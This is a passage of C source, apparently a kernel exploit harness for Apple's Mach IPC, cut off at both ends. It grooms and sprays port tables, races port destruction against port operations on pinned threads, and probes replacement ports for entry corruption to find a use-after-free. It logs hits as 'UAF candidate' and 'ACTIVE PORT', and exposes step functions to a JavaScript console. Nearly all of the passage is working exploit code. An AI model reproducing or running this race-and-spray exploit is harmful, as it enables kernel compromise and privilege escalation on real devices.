                mach_task_self(), R, MACH_NOTIFY_NO_SENDERS, 0, scan[j],
                MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
            if (prev != MACH_PORT_NULL) {
                snprintf(msg, sizeof msg,
                         "probe: prev!=0 j=%u kr=0x%x prev=0x%x att=%u",
                         j, pkr, prev, att);
                ipculog(msg);
            }
        }
        for (uint32_t j = 0; j < nc; j++)
            if (ctx.replacements[j] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), ctx.replacements[j]);
        usleep(2000);
        for (uint32_t j = 0; j < nc; j++) {
            int n = canary_drain(scan[j], 8, NULL);
            if (n > 2) {
                snprintf(msg, sizeof msg,
                         "chase: scan[%u] msgs=%d (poisoned cancel) att=%u",
                         j, n, att);
                ipculog(msg);
                hits = 4;
            }
        }
        for (uint32_t i = 0; i < rs.n_names; i++) {
            int n = canary_drain(rs.canaries[i], 8, NULL);
            if (n > 1) {
                snprintf(msg, sizeof msg,
                         "chase: canary[%u] msgs=%d att=%u", i, n, att);
                ipculog(msg);
                hits = 4;
            }
        }
        for (uint32_t j = 0; j < nc; j++) {
            if (sname[j] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), sname[j]);
            if (scan[j] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), scan[j]);
        }
        ctx.replace_count = 0;   /* destroyed by the chase */
    } else if (ctx.replace_count > 0) {
        for (uint32_t j = 0; j < ctx.replace_count; j++)
            if (ctx.replacements[j] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), ctx.replacements[j]);
    }

    if (g_reqsat_ring && (att % 8) == 7) {
        snprintf(msg, sizeof msg,
                 "ring: att=%u deliv=[%u %u %u %u %u %u %u %u] opok=[%u %u %u %u %u %u %u %u]",
                 att,
                 g_canary_deliv[0], g_canary_deliv[1], g_canary_deliv[2],
                 g_canary_deliv[3], g_canary_deliv[4], g_canary_deliv[5],
                 g_canary_deliv[6], g_canary_deliv[7],
                 g_canary_opok[0], g_canary_opok[1], g_canary_opok[2],
                 g_canary_opok[3], g_canary_opok[4], g_canary_opok[5],
                 g_canary_opok[6], g_canary_opok[7]);
        ipculog(msg);
    }
    if (op_ok && g_reqsat_ring) g_canary_opok[ring_idx]++;

    if ((att % 250) == 0) {
        snprintf(msg, sizeof msg,
                 "reqsat race: %u op_kr=0x%x opok=%d delivered=%u multi=%u hits=%d",
                 att, ctx.operate_kr, (int)op_ok, delivered, multi, hits);
        ipculog(msg);
    }

    if (!ctx.destroy_done)
        mach_port_destroy(mach_task_self(), rs.target);
    mach_port_destroy(mach_task_self(), g0);
    if (!g_reqsat_ring)
        mach_port_destroy(mach_task_self(), n_op);
    reqsat_teardown(&rs);
    return hits;
}

/* ---------------- corruption detection ---------------- */

static mach_port_t detect_entry_corruption(mach_port_t *ports, uint32_t count,
                                           char *detail, size_t detail_sz) {
    const mach_port_type_t EXPECTED =
        MACH_PORT_TYPE_RECEIVE | MACH_PORT_TYPE_SEND;
    for (uint32_t i = 0; i < count; i++) {
        if (ports[i] == MACH_PORT_NULL) continue;
        mach_port_type_t pt = 0;
        kern_return_t kr = mach_port_type(mach_task_self(), ports[i], &pt);
        if (kr != KERN_SUCCESS) {
            snprintf(detail, detail_sz,
                     "port[%u]=0x%x INVALID kr=0x%x (entry destroyed)",
                     i, ports[i], kr);
            return ports[i];
        }
        if (pt == MACH_PORT_TYPE_DEAD_NAME) {
            snprintf(detail, detail_sz,
                     "port[%u]=0x%x DEAD_NAME (ie_bits overwritten)",
                     i, ports[i]);
            return ports[i];
        }
        if (pt != EXPECTED) {
            snprintf(detail, detail_sz,
                     "port[%u]=0x%x type=0x%x expect=0x%x (ie_bits type corrupt)",
                     i, ports[i], pt, EXPECTED);
            return ports[i];
        }
        mach_port_urefs_t sr = 0;
        kr = mach_port_get_refs(mach_task_self(), ports[i],
                                MACH_PORT_RIGHT_SEND, &sr);
        if (kr == KERN_SUCCESS && sr != 1) {
            snprintf(detail, detail_sz,
                     "port[%u]=0x%x send_refs=%u (expected 1)",
                     i, ports[i], sr);
            return ports[i];
        }
        mach_port_status_t st;
        memset(&st, 0, sizeof st);
        mach_msg_type_number_t cnt = MACH_PORT_RECEIVE_STATUS_COUNT;
        kr = mach_port_get_attributes(mach_task_self(), ports[i],
                                      MACH_PORT_RECEIVE_STATUS,
                                      (mach_port_info_t)&st, &cnt);
        /* NOTE: mps_mscount==1 and qlimit==5 are NORMAL for fresh spray ports
         * (MAKE_SEND bumps mscount; qlimit is the default).  Real stale-write
         * signals are seqno/msgcount/sorights/nsrequest, which our spray never
         * sets. */
        if (kr == KERN_SUCCESS &&
            (st.mps_nsrequest || st.mps_sorights > 0 ||
             st.mps_msgcount > 0 || st.mps_seqno > 0)) {
            snprintf(detail, detail_sz,
                     "port[%u]=0x%x ns=%d so=%u msg=%u seq=%u "
                     "(stale-write indicators)",
                     i, ports[i], st.mps_nsrequest, st.mps_sorights,
                     st.mps_msgcount, st.mps_seqno);
            return ports[i];
        }
    }
    detail[0] = '\0';
    return MACH_PORT_NULL;
}

/* ---------------- JS-console step machine ---------------- */

int b27_ipcuf_rs_setup(void) {
    char msg[512];
    if (g_rs_up) return 0;
    memset(&g_groom, 0, sizeof g_groom);
    groom_fill(&g_groom);
    groom_poke_holes(&g_groom);
    memset(g_gc_expected, 0, sizeof g_gc_expected);
    memset(g_gc_received, 0, sizeof g_gc_received);
    memset(g_gc_mismatch, 0, sizeof g_gc_mismatch);
    memset(g_gc_flagged, 0, sizeof g_gc_flagged);
    g_gc_first_seen = 0; g_gc_first_att = 0; g_gc_first_delta = 0;
    g_rs_att = 0; g_rs_hits = 0; g_rs_buildfail = 0;
    uint32_t reg_ok = 0;
    for (uint32_t i = 0; i < g_groom.count; i++) {
        mach_port_t prev = MACH_PORT_NULL;
        uint32_t grp = i % IPCUF_CANARY_GROUPS;
        if (mach_port_insert_right(mach_task_self(), g_groom.ports[i],
                                   g_groom.ports[i],
                                   MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS)
            continue;
        if (g_gc_canary[grp] == MACH_PORT_NULL) {
            if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                                   &g_gc_canary[grp]) != KERN_SUCCESS) {
                g_gc_canary[grp] = MACH_PORT_NULL;
                continue;
            }
            mach_port_limits_t lim;
            memset(&lim, 0, sizeof lim);
            lim.mpl_qlimit = 512;
            mach_msg_type_number_t lc = MACH_PORT_LIMITS_INFO_COUNT;
            mach_port_set_attributes(mach_task_self(), g_gc_canary[grp],
                                     MACH_PORT_LIMITS_INFO,
                                     (mach_port_info_t)&lim, lc);
        }
        if (mach_port_request_notification(mach_task_self(), g_groom.ports[i],
                                           MACH_NOTIFY_NO_SENDERS, 0,
                                           g_gc_canary[grp],
                                           MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                           &prev) == KERN_SUCCESS)
            reg_ok++;
    }
    g_rs_up = (reg_ok > 0);
    snprintf(msg, sizeof msg, "rs_setup: reg=%u/%u spin=%u",
             reg_ok, g_groom.count, g_rs_spin);
    ipculog(msg);
    return g_rs_up ? 0 : -1;
}

int b27_ipcuf_rs_step(double n_) {
    char msg[512];
    if (!g_rs_up) return -2;
    uint32_t n = (n_ > 0 && n_ < 5000) ? (uint32_t)n_ : 1;
    for (uint32_t i = 0; i < n; i++) {
        uint32_t att = g_rs_att;
        int r = reqsat_attempt(att, 0);
        if (r < 0) g_rs_buildfail++;
        if (r == 1) g_rs_hits++;

        /* probe window: rotate through the groom ports */
        uint32_t pn = g_groom.count;
        if (pn > 0 && g_probe_window_on) {
            uint32_t start = (att * g_rs_probe_window) % pn;
            uint32_t len = g_rs_probe_window;
            if (start + len > pn) len = pn - start;
            for (uint32_t j = 0; j < len; j++) {
                uint32_t gi = start + j;
                if (g_groom.ports[gi] == MACH_PORT_NULL) continue;
                uint32_t grp = gi % IPCUF_CANARY_GROUPS;
                mach_port_t prev = MACH_PORT_NULL;
                (void)mach_port_request_notification(
                    mach_task_self(), g_groom.ports[gi],
                    MACH_NOTIFY_NO_SENDERS, 0, g_gc_canary[grp],
                    MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
                if (prev != MACH_PORT_NULL) {
                    mach_port_deallocate(mach_task_self(), prev);
                    g_gc_expected[grp]++;
                }
            }
            usleep(2000);
            for (uint32_t k = 0; k < IPCUF_CANARY_GROUPS; k++) {
                if (g_gc_canary[k] == MACH_PORT_NULL) continue;
                int nd = canary_drain(g_gc_canary[k], 512, NULL);
                g_gc_received[k] += (uint32_t)nd;
                if (g_gc_received[k] != g_gc_expected[k])
                    g_gc_mismatch[k]++;
            }
        }
        g_rs_att++;
    }
    snprintf(msg, sizeof msg,
             "rs_step: att=%u hits=%u buildfail=%u mism=%u",
             g_rs_att, g_rs_hits, g_rs_buildfail,
             g_gc_mismatch[0] + g_gc_mismatch[1] + g_gc_mismatch[2] +
             g_gc_mismatch[3]);
    ipculog(msg);
    return 0;
}

void b27_ipcuf_rs_stop(void) {
    if (!g_rs_up) return;
    groom_cleanup(&g_groom);
    memset(&g_groom, 0, sizeof g_groom);
    for (uint32_t k = 0; k < IPCUF_CANARY_GROUPS; k++)
        if (g_gc_canary[k] != MACH_PORT_NULL)
            mach_port_destroy(mach_task_self(), g_gc_canary[k]);
    memset(g_gc_canary, 0, sizeof g_gc_canary);
    g_rs_up = 0;
}

const char *b27_ipcuf_rs_state(void) {
    static char out[512];
    snprintf(out, sizeof out,
             "up=%d att=%u hits=%u buildfail=%u spin=%u win=%u mism=[%u %u %u %u]",
             g_rs_up, g_rs_att, g_rs_hits, g_rs_buildfail, g_rs_spin,
             g_rs_probe_window,
             g_gc_mismatch[0], g_gc_mismatch[1], g_gc_mismatch[2],
             g_gc_mismatch[3]);
    return out;
}

void b27_ipcuf_rs_spin(double v) {
    g_rs_spin = (v >= 0 && v <= 0x7f) ? (uint32_t)v : 0;
}

void b27_ipcuf_rs_window(double on, double win) {
    g_probe_window_on = (on != 0) ? 1 : 0;
    if (win >= 64 && win <= 5049) g_rs_probe_window = (uint32_t)win;
}

/* ---------------- calibration ---------------- */

typedef struct {
    uint32_t variant;
    uint32_t overlap;
    uint32_t confused;
    uint32_t op_fail;
    uint32_t attempts;
} cal_result_t;

static cal_result_t calibrate(uint32_t variant, uint32_t iters) {
    cal_result_t r;
    memset(&r, 0, sizeof r);
    r.variant = variant;
    r.attempts = iters;
    op_fn_t op = variant_fn(variant);
    if (!op) return r;

    for (uint32_t i = 0; i < iters; i++) {
        mach_port_t target = MACH_PORT_NULL, notify = MACH_PORT_NULL;
        kern_return_t kr;
        if (variant == 4) {
            if (!g_makeport || g_makeport(g_devnull_fd, &target) != 0) continue;
        } else {
            kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &target);
            if (kr != KERN_SUCCESS) continue;
            kr = mach_port_insert_right(mach_task_self(), target, target,
                                        MACH_MSG_TYPE_MAKE_SEND);
            if (kr != KERN_SUCCESS) { mach_port_deallocate(mach_task_self(), target); continue; }
            kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &notify);
            if (kr != KERN_SUCCESS) { mach_port_destroy(mach_task_self(), target); continue; }
            kr = mach_port_insert_right(mach_task_self(), notify, notify,
                                        MACH_MSG_TYPE_MAKE_SEND);
            if (kr != KERN_SUCCESS) {
                mach_port_deallocate(mach_task_self(), notify);
                mach_port_destroy(mach_task_self(), target);
                continue;
            }
        }
        race_ctx_t ctx;
        memset(&ctx, 0, sizeof ctx);
        ctx.target = target;
        ctx.notify_port = notify;
        ctx.variant = variant;

        pthread_t td, to, ts;
        pthread_create(&ts, NULL, thread_spray_replace, &ctx);
        pthread_create(&to, NULL, op, &ctx);
        pthread_create(&td, NULL, thread_destroy, &ctx);
        pin_thread_to_cpu(td, 1);
        pin_thread_to_cpu(to, 1);
        pin_thread_to_cpu(ts, 1);
        usleep(5);
        ctx.go_operate = true;
        __asm__ volatile("dmb ish" ::: "memory");
        if (variant == 4) {
            for (volatile int d = 0; d < 50; d++) {}
        }
        ctx.go_destroy = true;
        __asm__ volatile("dmb ish" ::: "memory");
        pthread_join(td, NULL);
        pthread_join(to, NULL);
        ctx.stop_spray = true;
        pthread_join(ts, NULL);

        if (ctx.destroy_done && ctx.operate_kr == KERN_SUCCESS) r.overlap++;
        else if (ctx.destroy_done) r.op_fail++;

        if (ctx.destroy_done && ctx.replace_count > 0) {
            char det[128];
            if (detect_entry_corruption(ctx.replacements, ctx.replace_count,
                                        det, sizeof det) != MACH_PORT_NULL)
                r.confused++;
        }
        for (uint32_t j = 0; j < ctx.replace_count; j++)
            if (ctx.replacements[j] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), ctx.replacements[j]);
        if (notify != MACH_PORT_NULL) mach_port_destroy(mach_task_self(), notify);
        if (!ctx.destroy_done) mach_port_destroy(mach_task_self(), target);
    }
    return r;
}

/* ---------------- result buffer ---------------- */

static char g_result[4096];
static mach_port_t g_confused_port = MACH_PORT_NULL;

const char *b27_ipcuf_result(void) { return g_result; }

/* ---------------- main entry ---------------- */

const char *b27_ipcuf_run(double mode) {
    char msg[512];
    g_result[0] = 0;
    g_confused_port = MACH_PORT_NULL;
    g_logcount = 0;
    g_loghead = 0;

    uint32_t forced = (mode >= 1 && mode <= 11) ? (uint32_t)mode : 0;

    g_makeport = (fileport_makeport_fn)dlsym(((void *)-2), "fileport_makeport");
    g_makefd = (fileport_makefd_fn)dlsym(((void *)-2), "fileport_makefd");
    if (g_devnull_fd < 0)
        g_devnull_fd = open("/dev/null", O_RDONLY);
    if (g_devnull_fd < 0) {
        snprintf(g_result, sizeof g_result, "no-devnull");
        return g_result;
    }
    snprintf(msg, sizeof msg,
             "mode=%u makeport=%d makefd=%d fd=%d",
             forced, g_makeport != NULL, g_makefd != NULL, g_devnull_fd);
    ipculog(msg);
    snprintf(g_result, sizeof g_result, "%s", msg);

    /* mode 11: mode 10 probe accounting WITHOUT the race (control) */
    if (forced == 10 || forced == 11) {
        memset(&g_groom, 0, sizeof g_groom);
        groom_fill(&g_groom);
        groom_poke_holes(&g_groom);
        snprintf(msg, sizeof msg, "groom: holding=%u freed=%u",
                 g_groom.count, IPCUF_SPRAY_COUNT - g_groom.count);
        ipculog(msg);
        memset(g_gc_expected, 0, sizeof g_gc_expected);
        memset(g_gc_received, 0, sizeof g_gc_received);
        memset(g_gc_mismatch, 0, sizeof g_gc_mismatch);
        memset(g_gc_flagged, 0, sizeof g_gc_flagged);
        uint32_t reg_ok = 0;
        for (uint32_t i = 0; i < g_groom.count; i++) {
            mach_port_t prev = MACH_PORT_NULL;
            uint32_t grp = i % IPCUF_CANARY_GROUPS;
            if (mach_port_insert_right(mach_task_self(), g_groom.ports[i],
                                       g_groom.ports[i],
                                       MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS)
                continue;
            if (g_gc_canary[grp] == MACH_PORT_NULL) {
                if (mach_port_allocate(mach_task_self(),
                                       MACH_PORT_RIGHT_RECEIVE,
                                       &g_gc_canary[grp]) != KERN_SUCCESS) {
                    g_gc_canary[grp] = MACH_PORT_NULL;
                    continue;
                }
                mach_port_limits_t lim;
                memset(&lim, 0, sizeof lim);
                lim.mpl_qlimit = 512;
                mach_msg_type_number_t lc = MACH_PORT_LIMITS_INFO_COUNT;
                mach_port_set_attributes(mach_task_self(), g_gc_canary[grp],
                                         MACH_PORT_LIMITS_INFO,
                                         (mach_port_info_t)&lim, lc);
            }
            if (mach_port_request_notification(mach_task_self(),
                                               g_groom.ports[i],
                                               MACH_NOTIFY_NO_SENDERS, 0,
                                               g_gc_canary[grp],
                                               MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                               &prev) == KERN_SUCCESS)
                reg_ok++;
        }
        snprintf(msg, sizeof msg, "gc: registrations=%u/%u",
                 reg_ok, g_groom.count);
        ipculog(msg);

        uint32_t hits = 0, buildfail = 0, mismatches = 0;
        for (uint32_t att = 0; att < IPCUF_REQ_RACE_ITERS; att++) {
            int r = 0;
            if (forced != 11) r = reqsat_attempt(att, 0);
            if (r < 0) buildfail++;
            if (r == 1) hits++;
            if (r == 2) hits++;

            /* probe window: rotate through the groom ports */
            uint32_t n = g_groom.count;
            if (n > 0) {
                uint32_t start = (att * IPCUF_PROBE_WINDOW) % n;
                uint32_t len = IPCUF_PROBE_WINDOW;
                if (start + len > n) len = n - start;
                for (uint32_t i = 0; i < len; i++) {
                    uint32_t gi = start + i;
                    if (g_groom.ports[gi] == MACH_PORT_NULL) continue;
                    uint32_t grp = gi % IPCUF_CANARY_GROUPS;
                    mach_port_t prev = MACH_PORT_NULL;
                    (void)mach_port_request_notification(
                        mach_task_self(), g_groom.ports[gi],
                        MACH_NOTIFY_NO_SENDERS, 0, g_gc_canary[grp],
                        MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
                    if (prev != MACH_PORT_NULL) {
                        mach_port_deallocate(mach_task_self(), prev);
                        g_gc_expected[grp]++;
                    }
                }
                usleep(2000);
                for (uint32_t k = 0; k < IPCUF_CANARY_GROUPS; k++) {
                    if (g_gc_canary[k] == MACH_PORT_NULL) continue;
                    int nd = canary_drain(g_gc_canary[k], 512, NULL);
                    g_gc_received[k] += (uint32_t)nd;
                    if (g_gc_received[k] != g_gc_expected[k]) {
                        g_gc_mismatch[k]++;
                        if (!g_gc_flagged[k]) {
                            g_gc_flagged[k] = 1;
                            mismatches++;
                            if (!g_gc_first_seen) {
                                g_gc_first_seen = 1;
                                g_gc_first_att = att;
                                g_gc_first_delta =
                                    (int)g_gc_received[k] - (int)g_gc_expected[k];
                            }
                            snprintf(msg, sizeof msg,
                                     "GC MISMATCH canary[%u] recv=%u exp=%u att=%u",
                                     k, g_gc_received[k], g_gc_expected[k], att);
                            ipculog(msg);
                        }
                    }
                }
            }

        }
        uint32_t flagged = 0;
        for (uint32_t k = 0; k < IPCUF_CANARY_GROUPS; k++)
            if (g_gc_mismatch[k]) flagged++;
        snprintf(msg, sizeof msg,
                 "RESULT gc10 att=%u buildfail=%u hits=%u flagged_groups=%u mismatches=%u first_att=%u first_delta=%d sweeps=%u sweep_anom=%d",
                 IPCUF_REQ_RACE_ITERS, buildfail, hits, flagged, mismatches,
                 g_gc_first_att, g_gc_first_delta);
        ipculog(msg);
        snprintf(g_result, sizeof g_result, "%s", msg);
        for (uint32_t k = 0; k < IPCUF_CANARY_GROUPS; k++)
            if (g_gc_canary[k] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), g_gc_canary[k]);
        g_gc_first_seen = 0; g_gc_first_att = 0; g_gc_first_delta = 0;
        groom_cleanup(&g_groom);
        memset(&g_groom, 0, sizeof g_groom);
        return g_result;
    }

    /* mode 9: poisoned-cancel probe pool + space-grow regime race */
    if (forced == 9) {
        memset(&g_groom, 0, sizeof g_groom);
        groom_fill(&g_groom);
        groom_poke_holes(&g_groom);
        snprintf(msg, sizeof msg, "groom: holding=%u freed=%u",
                 g_groom.count, IPCUF_SPRAY_COUNT - g_groom.count);
        ipculog(msg);
        if (!poison_pool_build(msg, sizeof msg)) {
            snprintf(g_result, sizeof g_result, "poison pool failed");
            groom_cleanup(&g_groom);
            return g_result;
        }
        uint32_t hits = 0, buildfail = 0, panoms = 0;
        for (uint32_t att = 0; att < IPCUF_REQ_RACE_ITERS; att++) {
            int r = reqsat_attempt(att, 0);
            if (r < 0) buildfail++;
            if (r == 1) hits++;
            if (r == 2) hits++;
            panoms += (uint32_t)poison_pool_probe(att);
        }
        snprintf(msg, sizeof msg,
                 "RESULT poison9 att=%u buildfail=%u hits=%u canary_anomalies=%u",
                 IPCUF_REQ_RACE_ITERS, buildfail, hits, panoms);
        ipculog(msg);
        snprintf(g_result, sizeof g_result, "%s", msg);
        poison_pool_teardown();
        groom_cleanup(&g_groom);
        memset(&g_groom, 0, sizeof g_groom);
        return g_result;
    }

    /* mode 8: reqsat race inside the space-grow regime (old groom) */
    if (forced == 8) {
        memset(&g_groom, 0, sizeof g_groom);
        groom_fill(&g_groom);
        groom_poke_holes(&g_groom);
        snprintf(msg, sizeof msg, "groom: holding=%u freed=%u",
                 g_groom.count, IPCUF_SPRAY_COUNT - g_groom.count);
        ipculog(msg);
        uint32_t hits = 0, buildfail = 0;
        for (uint32_t att = 0; att < IPCUF_REQ_RACE_ITERS; att++) {
            int r = reqsat_attempt(att, 0);
            if (r < 0) buildfail++;
            if (r == 1) hits++;
            if (r == 2) hits++;
        }
        snprintf(msg, sizeof msg,
                 "RESULT groom8 att=%u buildfail=%u hits=%u",
                 IPCUF_REQ_RACE_ITERS, buildfail, hits);
        ipculog(msg);
        snprintf(g_result, sizeof g_result, "%s", msg);
        groom_cleanup(&g_groom);
        memset(&g_groom, 0, sizeof g_groom);
        return g_result;
    }

    /* mode 7: ring mode = mode 5 with persistent per-attempt canaries */
    if (forced == 7) {
        g_reqsat_ring = 1;
        memset(g_canary_used, 0, sizeof g_canary_used);
        memset(g_canary_deliv, 0, sizeof g_canary_deliv);
        memset(g_canary_opok, 0, sizeof g_canary_opok);
        for (uint32_t i = 0; i < IPCUF_CANARY_RING; i++) {
            if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                                   &g_canary_ring[i]) != KERN_SUCCESS) {
                g_canary_ring[i] = MACH_PORT_NULL;
                snprintf(msg, sizeof msg, "ring alloc failed i=%u", i);
                ipculog(msg);
            }
        }
        uint32_t hits = 0, buildfail = 0;
        for (uint32_t att = 0; att < IPCUF_REQ_RACE_ITERS; att++) {
            int r = reqsat_attempt(att, 0);
            if (r < 0) buildfail++;
            if (r == 1) hits++;
            if (r == 2) hits++;
        }
        snprintf(msg, sizeof msg,
                 "RESULT ring att=%u buildfail=%u hits=%u "
                 "deliv=[%u %u %u %u %u %u %u %u] "
                 "used=[%u %u %u %u %u %u %u %u] "
                 "opok=[%u %u %u %u %u %u %u %u]",
                 IPCUF_REQ_RACE_ITERS, buildfail, hits,
                 g_canary_deliv[0], g_canary_deliv[1], g_canary_deliv[2],
                 g_canary_deliv[3], g_canary_deliv[4], g_canary_deliv[5],
                 g_canary_deliv[6], g_canary_deliv[7],
                 g_canary_used[0], g_canary_used[1], g_canary_used[2],
                 g_canary_used[3], g_canary_used[4], g_canary_used[5],
                 g_canary_used[6], g_canary_used[7],
                 g_canary_opok[0], g_canary_opok[1], g_canary_opok[2],
                 g_canary_opok[3], g_canary_opok[4], g_canary_opok[5],
                 g_canary_opok[6], g_canary_opok[7]);
        ipculog(msg);
        snprintf(g_result, sizeof g_result, "%s", msg);
        for (uint32_t i = 0; i < IPCUF_CANARY_RING; i++)
            if (g_canary_ring[i] != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), g_canary_ring[i]);
        g_reqsat_ring = 0;
        return g_result;
    }

    /* mode 5: request-table saturation + grow-window race (R16) */
    if (forced == 5 || forced == 6) {
        g_reqsat_chase = (forced == 6) ? 1 : 0;
        uint32_t hits = 0, buildfail = 0;
        for (uint32_t att = 0; att < IPCUF_REQ_RACE_ITERS; att++) {
            int r = reqsat_attempt(att, 0);
            if (r < 0) buildfail++;
            if (r == 1) hits++;
            if (r == 2) hits++;
            if (r == 4) hits++;
        }
        snprintf(msg, sizeof msg,
                 "RESULT reqsat att=%u buildfail=%u hits=%u",
                 IPCUF_REQ_RACE_ITERS, buildfail, hits);
        ipculog(msg);
        snprintf(g_result, sizeof g_result, "%s", msg);
        return g_result;
    }

    groom_t groom;
    memset(&groom, 0, sizeof groom);
    bool found_active = false;
    uint32_t total_inactive = 0;
    uint32_t race_attempts = 0, race_wins = 0;
    uint32_t best_variant = forced;
    uint32_t best_confused = 0, best_overlap = 0;

    for (uint32_t outer = 0;
         outer < IPCUF_MAX_OUTER_RETRIES && !found_active; outer++) {
        if (outer > 0) {
            groom_cleanup(&groom);
            memset(&groom, 0, sizeof groom);
            snprintf(msg, sizeof msg,
                     "outer retry %u/%u inactive_total=%u",
                     outer + 1, IPCUF_MAX_OUTER_RETRIES, total_inactive);
            ipculog(msg);
        }

        /* phase 1: grooming */
        groom_fill(&groom);
        groom_poke_holes(&groom);
        snprintf(msg, sizeof msg,
                 "groom: holding=%u freed=%u",
                 groom.count, IPCUF_SPRAY_COUNT - groom.count);
        ipculog(msg);

        /* phase 2: calibration */
        if (forced == 0) {
            static const char *vn[5] =
                { "notify", "insert", "extract", "ool_send", "fileport" };
            for (uint32_t v = 0; v < IPCUF_VARIANTS; v++) {
                cal_result_t c = calibrate(v, IPCUF_CAL_ITERS);
                double rate = c.attempts ?
                    (double)c.overlap / c.attempts * 100.0 : 0.0;
                snprintf(msg, sizeof msg,
                         "cal[%u] %s: overlap=%u/%u (%.1f%%) confused=%u fail=%u",
                         v, vn[v], c.overlap, c.attempts, rate,
                         c.confused, c.op_fail);
                ipculog(msg);
                if (c.confused > best_confused ||
                    (c.confused == best_confused && c.overlap > best_overlap)) {
                    best_confused = c.confused;
                    best_overlap = c.overlap;
                    best_variant = v;
                }
            }
            snprintf(msg, sizeof msg, "best: variant=%u confused=%u olap=%u",
                     best_variant, best_confused, best_overlap);
            ipculog(msg);
            if (best_confused == 0 && best_overlap == 0) {
                if (outer == 0) {
                    ipculog("zero signal on first round - stopping");
                    break;
                }
                continue;
            }
        }

        /* phase 3: trigger loop */
        op_fn_t op = variant_fn(best_variant);
        if (!op) break;
        uint32_t n_overlap = 0, n_fail = 0, n_invalid = 0;

        for (uint32_t att = 0;
             att < IPCUF_RACE_ITERATIONS && !found_active; att++) {
            race_attempts++;
            mach_port_t target = MACH_PORT_NULL, ns_port = MACH_PORT_NULL;
            kern_return_t kr;
            if (best_variant == 4) {
                if (!g_makeport || g_makeport(g_devnull_fd, &target) != 0)
                    continue;
            } else {
                kr = mach_port_allocate(mach_task_self(),
                                        MACH_PORT_RIGHT_RECEIVE, &target);
                if (kr != KERN_SUCCESS) continue;
                kr = mach_port_insert_right(mach_task_self(), target, target,
                                            MACH_MSG_TYPE_MAKE_SEND);
                if (kr != KERN_SUCCESS) {
                    mach_port_deallocate(mach_task_self(), target);
                    continue;
                }
                kr = mach_port_allocate(mach_task_self(),
                                        MACH_PORT_RIGHT_RECEIVE, &ns_port);
                if (kr != KERN_SUCCESS) {
                    mach_port_destroy(mach_task_self(), target);
                    continue;
                }
                kr = mach_port_insert_right(mach_task_self(), ns_port, ns_port,
                                            MACH_MSG_TYPE_MAKE_SEND);
                if (kr != KERN_SUCCESS) {
                    mach_port_deallocate(mach_task_self(), ns_port);
                    mach_port_destroy(mach_task_self(), target);
                    continue;
                }
                mach_port_t prev = MACH_PORT_NULL;
                mach_port_request_notification(mach_task_self(), target,
                                               MACH_NOTIFY_NO_SENDERS, 1,
                                               ns_port,
                                               MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                               &prev);
            }

            race_ctx_t ctx;
            memset(&ctx, 0, sizeof ctx);
            ctx.target = target;
            ctx.notify_port = ns_port;
            ctx.variant = best_variant;

            pthread_t td, to, ts;
            pthread_create(&ts, NULL, thread_spray_replace, &ctx);
            pthread_create(&to, NULL, op, &ctx);
            pthread_create(&td, NULL, thread_destroy, &ctx);
            pin_thread_to_cpu(td, 1);
            pin_thread_to_cpu(to, 1);
            pin_thread_to_cpu(ts, 1);
            usleep(3 + (int)(att & 0x7));
            ctx.go_operate = true;
            __asm__ volatile("dmb ish" ::: "memory");
            if (best_variant == 4) {
                for (volatile int d = 0; d < 50; d++) {}
            }
            ctx.go_destroy = true;
            __asm__ volatile("dmb ish" ::: "memory");
            pthread_join(td, NULL);
            pthread_join(to, NULL);
            ctx.stop_spray = true;
            pthread_join(ts, NULL);

            if (ctx.destroy_done && ctx.operate_kr == KERN_SUCCESS) {
                n_overlap++;
                race_wins++;
            } else if (ctx.destroy_done) {
                n_fail++;
                if (ctx.operate_kr == 0x4 || ctx.operate_kr == 0x100)
                    n_invalid++;
            }

            if (ctx.destroy_done && ctx.replace_count > 0) {
                char det[256];
                mach_port_t cp = detect_entry_corruption(
                    ctx.replacements, ctx.replace_count, det, sizeof det);
                if (cp != MACH_PORT_NULL) {
                    snprintf(msg, sizeof msg,
                             "UAF candidate att=%u op_kr=0x%x %s",
                             att, ctx.operate_kr, det);
                    ipculog(msg);

                    mach_port_context_t active_test = 0;
                    kern_return_t akr = mach_port_get_context(
                        mach_task_self(), cp, &active_test);
                    if (akr != KERN_SUCCESS) {
                        total_inactive++;
                        snprintf(msg, sizeof msg,
                                 "port 0x%x INACTIVE kr=0x%x %u/%u",
                                 cp, akr, total_inactive,
                                 IPCUF_MAX_ACTIVE_RETRIES);
                        ipculog(msg);
                        mach_port_destroy(mach_task_self(), cp);
                    } else {
                        found_active = true;
                        g_confused_port = cp;
                        snprintf(msg, sizeof msg,
                                 "ACTIVE PORT 0x%x ctx=0x%llx inactive_before=%u",
                                 cp, (uint64_t)active_test, total_inactive);
                        ipculog(msg);
                    }
                    for (uint32_t j = 0; j < ctx.replace_count; j++)
                        if (ctx.replacements[j] == cp)
                            ctx.replacements[j] = MACH_PORT_NULL;
                }
            }

            if (!ctx.destroy_done)
                mach_port_destroy(mach_task_self(), target);
            for (uint32_t j = 0; j < ctx.replace_count; j++)
                if (ctx.replacements[j] != MACH_PORT_NULL)
                    mach_port_destroy(mach_task_self(), ctx.replacements[j]);
            if (ns_port != MACH_PORT_NULL)
                mach_port_destroy(mach_task_self(), ns_port);

            if ((att % 2000) == 0) {
                snprintf(msg, sizeof msg,
                         "race: %u/%u olap=%u fail=%u invn=%u inact=%u",
                         att, IPCUF_RACE_ITERATIONS, n_overlap, n_fail,
                         n_invalid, total_inactive);
                ipculog(msg);
            }
        }

        snprintf(msg, sizeof msg,
                 "race done: %u att %u olap %u fail %u invn found=%d",
